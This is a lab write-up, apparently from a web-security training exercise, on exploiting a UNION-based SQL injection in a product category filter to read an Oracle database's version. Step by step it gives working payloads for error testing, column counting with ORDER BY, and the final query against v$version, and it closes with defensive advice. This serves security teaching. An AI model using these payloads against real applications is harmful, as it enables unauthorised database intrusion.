# Lab: SQL Injection Attack – Querying the Database Type and Version (Oracle)

## Lab Overview

This lab demonstrates a UNION-based SQL injection vulnerability in a product category filter. The objective was to retrieve the database version string from an Oracle backend.

The application failed to properly sanitize user input in the `category` parameter, allowing SQL injection.

---

## Objective

Retrieve and display the Oracle database version string by exploiting a UNION-based SQL injection vulnerability.

---

## Step 1: Identify the Injection Point

The vulnerable parameter:

```
/filter?category=Gifts
```

Testing with a single quote:

```
'
```

Result:

* The application returned a server error.
* This confirmed that the input was being interpreted as part of a SQL query.

---

## Step 2: Determine the Number of Columns

To perform a UNION attack, the number of columns in the original query must be identified.

Payloads used:

```
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
```

Observations:

* `ORDER BY 1` → Successful
* `ORDER BY 2` → Successful
* `ORDER BY 3` → Error

Conclusion:
The original query contains **2 columns**.

---

## Step 3: Test UNION Compatibility

Since the query has 2 columns, the UNION statement must also return 2 columns.

Test payload:

```
' UNION SELECT NULL,NULL FROM dual--
```

Notes:

* Oracle requires `FROM dual` when selecting constant values.
* `NULL` is used to prevent datatype mismatch errors.

Result:

* No error occurred.
* UNION injection confirmed.

---

## Step 4: Identify Reflected Column

To determine which column is displayed in the response:

```
' UNION SELECT 'a','b' FROM dual--
```

Observation:

* The first column was reflected in the page response.

Conclusion:
The first column can be used to extract data.

---

## Step 5: Extract Oracle Database Version

Oracle stores version information in the system view:

```
v$version
```

The relevant column:

```
banner
```

Final exploit payload:

```
' UNION SELECT banner,NULL FROM v$version--
```

Result:
The application displayed the Oracle database version string, such as:

```
CORE 11.2.0.2.0 Production
```

---

## Key Concepts Learned

* Identifying SQL injection via error-based testing
* Determining column count using ORDER BY
* Matching column counts for UNION queries
* Using NULL to prevent datatype mismatch
* Extracting system information from Oracle internal views
* Leveraging `v$version` to retrieve database version details

---

## Screenshot

Below is the captured evidence showing successful retrieval of the Oracle version string:

![Oracle Version Output](Screenshot_2026-03-19_14-05-56.png)

---

## Conclusion

This lab demonstrated how improper input validation allows attackers to manipulate SQL queries using UNION-based injection techniques. By carefully enumerating columns and identifying reflected output, sensitive system-level information such as database version details can be extracted.

This vulnerability highlights the importance of:

* Parameterized queries
* Proper input validation
* Least-privilege database configuration

---
